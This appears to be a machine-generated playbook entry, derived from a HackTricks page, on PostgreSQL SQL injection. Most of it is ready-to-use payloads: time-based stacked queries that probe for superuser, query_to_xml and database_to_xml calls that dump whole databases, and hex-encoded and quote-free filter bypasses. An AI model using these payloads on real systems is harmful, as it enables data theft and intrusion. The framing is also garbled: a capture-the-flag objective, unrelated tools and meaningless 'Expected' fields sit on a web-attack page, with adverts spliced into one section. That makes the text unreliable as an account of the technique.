# PostgreSQL injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EC4244199A608DF9`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/postgresql-injection/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The PostgreSQL module dblink offers capabilities for connecting to other PostgreSQL instances and executing TCP connections. These features, combined with the COPY FROM functionality, enable actions like privilege escalation, port scanning, and NTLM challenge response capture. For detailed methods on executing these attacks check how to perform these attacks.

## Concept

The PostgreSQL module dblink offers capabilities for connecting to other PostgreSQL instances and executing TCP connections. These features, combined with the COPY FROM functionality, enable actions like privilege escalation, port scanning, and NTLM challenge response capture. For detailed methods on executing these attacks check how to perform these attacks.

## Objective

Reproduce the documented solution for PostgreSQL injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Stacked Queries
- XML tricks
- XML tricks (command 2)
- Strings in Hex

## Tools

strings, file

## Phases

### analysis: Stacked Queries

Remember that postgresql support stacked queries, but several application will throw an error if 2 responses are returned when expecting just 1. But, you can still abuse the stacked queries via Time injection:

Documented artifact:
id=1; select pg_sleep(10);-- -
1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -

**Expected:** returned when expecting just 1.

### analysis: XML tricks

query\_to\_xml This function will return all the data in XML format in just one file. It's ideal if you want to dump a lot of data in just 1 row: database\_to\_xml This function will dump the whole database in XML format in just 1 row (be careful if the database is very big as you may DoS it or even your own client):

Documented artifact:
SELECT query_to_xml('select * from pg_user',true,true,'');

**Expected:** return all the data in XML format in just one file.

### analysis: XML tricks (command 2)

query\_to\_xml This function will return all the data in XML format in just one file. It's ideal if you want to dump a lot of data in just 1 row: database\_to\_xml This function will dump the whole database in XML format in just 1 row (be careful if the database is very big as you may DoS it or even your own client):

Documented artifact:
SELECT database_to_xml(true,true,'');

**Expected:** return all the data in XML format in just one file.

### analysis: Strings in Hex

If you can run queries passing them inside a string (for example using the query_to_xml function). You can use the convert\_from to pass the string as hex and bypass filters this way: {% code overflow="wrap" %}

Documented artifact:
select encode('select cast(string_agg(table_name, '','') as int) from information_schema.tables', 'hex'), convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573', 'UTF8');

# Bypass via stacked queries + error based + query_to_xml with hex
;select query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573','UTF8'),true,true,'')-- -h

# Bypass via boolean + error based + query_to_xml with hex
1 or '1' = (query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573','UTF8'),true,true,''))::text-- -

### analysis: Forbidden quotes

If cannot use quotes for your payload you could bypass this with CHR for basic clauses (_character concatenation only works for basic queries such as SELECT, INSERT, DELETE, etc. It does not work for all SQL statements_): Or with $. This queries return the same results: If you are interested in hacking career and hack the unhackable - we are hiring! (_fluent polish written and spoken required_). {% embed url="https://www.stmcyber.com/careers" %} Learn AWS hacking from zero to hero with htARTE (H

**Expected:** SELECT CHR(65) || CHR(87) || CHR(65) || CHR(69);
...
SELECT 'hacktricks';
SELECT $$hacktricks$$;
SELECT $TAG$hacktricks$TAG$;

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/postgresql-injection/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
